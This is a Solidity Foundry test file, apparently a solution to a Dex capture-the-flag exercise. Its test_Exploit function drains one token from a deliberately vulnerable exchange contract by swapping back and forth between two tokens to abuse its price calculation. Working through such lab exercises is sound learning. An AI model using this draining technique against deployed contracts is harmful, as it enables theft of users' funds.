// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {Dex, SwappableToken} from "../src/Dex.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract DexTest is Test {
    SwappableToken public swappabletoken1;
    SwappableToken public swappabletoken2;
    Dex public dex;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dex = new Dex();
        swappabletoken1 = new SwappableToken(address(dex),"Swap","SW", 110);
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableToken(address(dex),"Swap","SW", 110);
        vm.label(address(swappabletoken2), "Token 2");
        dex.setTokens(address(swappabletoken1), address(swappabletoken2));

        dex.approve(address(dex), 100);
        dex.addLiquidity(address(swappabletoken1), 100);
        dex.addLiquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");
        
        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);
        

        //DO_NOT_TOUCH
    }

    function test_Exploit() public {
       //Execute the attacker here.
       vm.startPrank(attacker);

       swappabletoken1.approve(address(dex), type(uint256).max);
       swappabletoken2.approve(address(dex), type(uint256).max);

       address from = address(swappabletoken1);
       address to = address(swappabletoken2);

       uint256 step = 1;

       while (swappabletoken1.balanceOf(address(dex)) >0 ) {
        uint256 attackerBal = IERC20(from).balanceOf(attacker);
        uint256 dexBal  =  IERC20(from).balanceOf(address(dex));

        uint256 amountToSwap = attackerBal < dexBal ? attackerBal : dexBal;
        dex.swap(from,to, amountToSwap);

        (from, to) = (to, from);


       }
       vm.stopPrank();

       

        is_Drained();
    }

    function is_Drained () internal view{
         require(swappabletoken1.balanceOf(address(dex)) == 0);
    }

}
